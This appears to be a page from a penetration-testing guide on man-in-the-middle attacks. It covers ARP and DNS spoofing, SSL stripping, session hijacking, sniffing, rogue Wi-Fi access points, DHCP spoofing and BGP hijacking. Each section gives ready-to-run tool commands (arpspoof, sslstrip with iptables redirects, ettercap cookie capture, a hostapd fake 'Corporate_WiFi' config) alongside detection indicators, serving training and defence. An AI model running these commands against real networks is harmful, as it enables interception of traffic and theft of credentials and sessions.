# 🎭 MITM Attack Types

A comprehensive overview of different Man-in-the-Middle attack vectors, their mechanisms, and use cases.

---

## Table of Contents
- [ARP Spoofing](#arp-spoofing)
- [DNS Spoofing](#dns-spoofing)
- [SSL Stripping](#ssl-stripping)
- [Session Hijacking](#session-hijacking)
- [Packet Sniffing](#packet-sniffing)
- [Rogue Access Points](#rogue-access-points)
- [DHCP Spoofing](#dhcp-spoofing)
- [BGP Hijacking](#bgp-hijacking)

---

## ARP Spoofing

### What It Is
ARP (Address Resolution Protocol) spoofing manipulates the ARP cache of network devices to associate the attacker's MAC address with the IP address of a legitimate device (usually the gateway).

### How It Works
1. Attacker sends fake ARP replies to the network
2. Victim's ARP cache is poisoned
3. Traffic intended for the gateway flows through the attacker
4. Attacker forwards packets to maintain connectivity (optional)

### When to Use
- Internal network penetration testing
- Credential harvesting on local networks
- Traffic analysis in corporate environments
- Testing network segmentation

### Command Example
```bash
# Basic ARP spoofing
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1

# Bidirectional poisoning
arpspoof -i eth0 -t 192.168.1.100 -r 192.168.1.1
```

### Detection Indicators
- Duplicate MAC-to-IP mappings
- High volume of gratuitous ARP replies
- Sudden changes in ARP cache entries
- Multiple MACs claiming same IP

---

## DNS Spoofing

### What It Is
DNS spoofing (cache poisoning) provides false DNS responses to redirect victims from legitimate sites to attacker-controlled servers.

### How It Works
1. Attacker intercepts DNS queries (usually after ARP spoofing)
2. Sends fake DNS response before legitimate DNS server
3. Victim's DNS cache stores the malicious IP
4. Victim connects to attacker's server instead of legitimate one

### When to Use
- Phishing campaign testing
- Credential harvesting simulations
- Malware delivery testing
- Testing DNS security controls

### Command Example
```bash
# Using dnsspoof
echo "192.168.1.50 bank.com" > hosts.txt
dnsspoof -i eth0 -f hosts.txt

# Using ettercap
ettercap -T -q -M arp -P dns_spoof /target_ip//
```

### Detection Indicators
- Multiple DNS responses for same query
- DNS replies from unexpected sources
- Low TTL values (1-30 seconds)
- Unsolicited DNS responses

---

## SSL Stripping

### What It Is
SSL stripping downgrades HTTPS connections to HTTP, allowing the attacker to view encrypted traffic in plaintext while maintaining an encrypted connection with the server.

### How It Works
1. Attacker performs MITM (ARP/DNS spoofing)
2. Intercepts initial HTTPS request
3. Establishes HTTPS connection with server
4. Serves HTTP version to victim
5. Captures plaintext credentials/data

### When to Use
- Testing web application security
- Demonstrating HTTPS enforcement weaknesses
- Training security awareness
- Assessing SSL/TLS implementation

### Command Example
```bash
# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Start sslstrip
sslstrip -l 8080 -w sslstrip.log

# Redirect HTTP traffic
iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080

# Start ARP spoofing
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1
```

### Detection Indicators
- HTTPS request followed by HTTP response
- Certificate warnings/errors
- Protocol downgrade (port 443 → 80)
- HTTP status codes 301/302 redirecting HTTPS to HTTP

---

## Session Hijacking

### What It Is
Session hijacking steals or predicts session tokens to impersonate authenticated users without needing their credentials.

### How It Works
1. Attacker intercepts network traffic
2. Captures session cookies/tokens
3. Replays or uses stolen session tokens
4. Gains unauthorized access to victim's session

### When to Use
- Web application security testing
- Session management vulnerability assessment
- Cookie security evaluation
- Authentication bypass testing

### Command Example
```bash
# Capture cookies with ettercap
ettercap -T -q -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//

# Extract cookies from pcap
tcpdump -A -r capture.pcap | grep -i "cookie:"

# Using Wireshark filter
http.cookie or http.set_cookie
```

### Detection Indicators
- Multiple simultaneous sessions from different IPs
- Session activity from unusual locations
- Rapid session token changes
- Session cookies sent over HTTP

---

## Packet Sniffing

### What It Is
Passive monitoring of network traffic to capture unencrypted data without actively interfering with communications.

### How It Works
1. Network interface set to promiscuous mode
2. Captures all packets on the network segment
3. Analyzes captured packets for sensitive data
4. Extracts credentials, cookies, or other information

### When to Use
- Network baseline analysis
- Traffic pattern identification
- Vulnerability discovery
- Protocol analysis

### Command Example
```bash
# Enable promiscuous mode
ifconfig eth0 promisc

# Capture with tcpdump
tcpdump -i eth0 -w capture.pcap -v

# Capture HTTP POST data
tcpdump -i eth0 -A | grep -i "POST"

# Wireshark capture
wireshark -i eth0 -k
```

### Detection Indicators
- Interface in promiscuous mode
- Unusual network adapter behavior
- High volume of captured packets
- Network performance degradation

---

## Rogue Access Points

### What It Is
Creating a fake Wi-Fi access point that mimics a legitimate network to intercept wireless traffic.

### How It Works
1. Attacker creates AP with legitimate-looking SSID
2. Users connect thinking it's the real network
3. All traffic routes through attacker's system
4. Attacker captures/manipulates data

### When to Use
- Wireless security assessments
- Social engineering testing
- Guest network security evaluation
- Wi-Fi security training

### Command Example
```bash
# Create rogue AP with hostapd
# hostapd.conf
interface=wlan0
driver=nl80211
ssid=Corporate_WiFi
channel=6
hw_mode=g

# Start hostapd
hostapd hostapd.conf

# Configure DHCP
dnsmasq -C dnsmasq.conf -d

# Enable NAT
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

### Detection Indicators
- Multiple APs with identical SSIDs
- Unexpected signal strength variations
- MAC address anomalies
- Unusual DHCP server responses

---

## DHCP Spoofing

### What It Is
Rogue DHCP server provides malicious network configuration to clients, redirecting their traffic through the attacker.

### How It Works
1. Attacker runs rogue DHCP server
2. Responds faster than legitimate DHCP server
3. Provides malicious gateway/DNS configuration
4. All victim traffic routes through attacker

### When to Use
- Network infrastructure testing
- DHCP security assessment
- Gateway configuration validation
- Network access control testing

### Command Example
```bash
# Using yersinia
yersinia -G

# Using DHCP starvation then spoofing
dhcpstarv -i eth0
# Then run rogue DHCP server
dnsmasq --no-daemon --dhcp-range=192.168.1.50,192.168.1.100
```

### Detection Indicators
- Multiple DHCP servers on network
- Unexpected gateway assignments
- DNS server changes
- IP address conflicts

---

## BGP Hijacking

### What It Is
Border Gateway Protocol manipulation to redirect internet traffic through attacker-controlled autonomous systems.

### How It Works
1. Attacker announces false BGP routes
2. Internet routers accept malicious routes
3. Traffic destined for target IPs routes through attacker
4. Large-scale internet traffic interception possible

### When to Use
- ISP-level security testing (advanced)
- Internet routing security research
- Critical infrastructure assessments
- Nation-state level threat simulation

### Command Example
```bash
# BGP hijacking requires control of an AS
# Announce routes via BGP
# This is highly restricted and requires ISP cooperation

# Example using ExaBGP (research/lab only)
neighbor 192.0.2.1 {
    router-id 192.0.2.2;
    local-address 192.0.2.2;
    local-as 65001;
    peer-as 65000;
    
    announce {
        10.0.0.0/8 next-hop 192.0.2.2;
    }
}
```

### Detection Indicators
- Unexpected BGP route announcements
- AS path anomalies
- ROV (Route Origin Validation) failures
- RPKI validation errors

---

## Attack Comparison Matrix

| Attack Type | Difficulty | Stealth | Impact | Prerequisites |
|-------------|------------|---------|---------|---------------|
| ARP Spoofing | Low | Medium | High | Local network access |
| DNS Spoofing | Low | Medium | High | Local/network position |
| SSL Stripping | Medium | Low | Very High | MITM position established |
| Session Hijacking | Medium | High | High | Traffic interception |
| Packet Sniffing | Low | Very High | Medium | Network access |
| Rogue AP | Low | Low | Very High | Wireless capability |
| DHCP Spoofing | Medium | Medium | High | Network access |
| BGP Hijacking | Very High | Medium | Critical | AS control |

---

## When to Apply Each Attack

### Penetration Testing Scenarios

**Internal Network Assessment**
- Start with: ARP Spoofing → DNS Spoofing → SSL Stripping
- Goal: Demonstrate credential capture risk

**Wireless Security Assessment**
- Start with: Rogue Access Point → Packet Sniffing
- Goal: Test user awareness and traffic encryption

**Web Application Testing**
- Start with: Session Hijacking → SSL Stripping
- Goal: Validate session management and HTTPS enforcement

**Infrastructure Testing**
- Start with: DHCP Spoofing → DNS Spoofing
- Goal: Test network segmentation and security controls

---

## Legal Reminder

All these techniques should only be used on:
- Networks you own
- Systems with written authorization
- Lab/testing environments
- Authorized penetration testing engagements

**Never perform these attacks without explicit permission.**

---

[← Back to Main](./README.md) | [Next: Prerequisites & Lab Setup →](./Prerequisites-Lab-Setup.md)
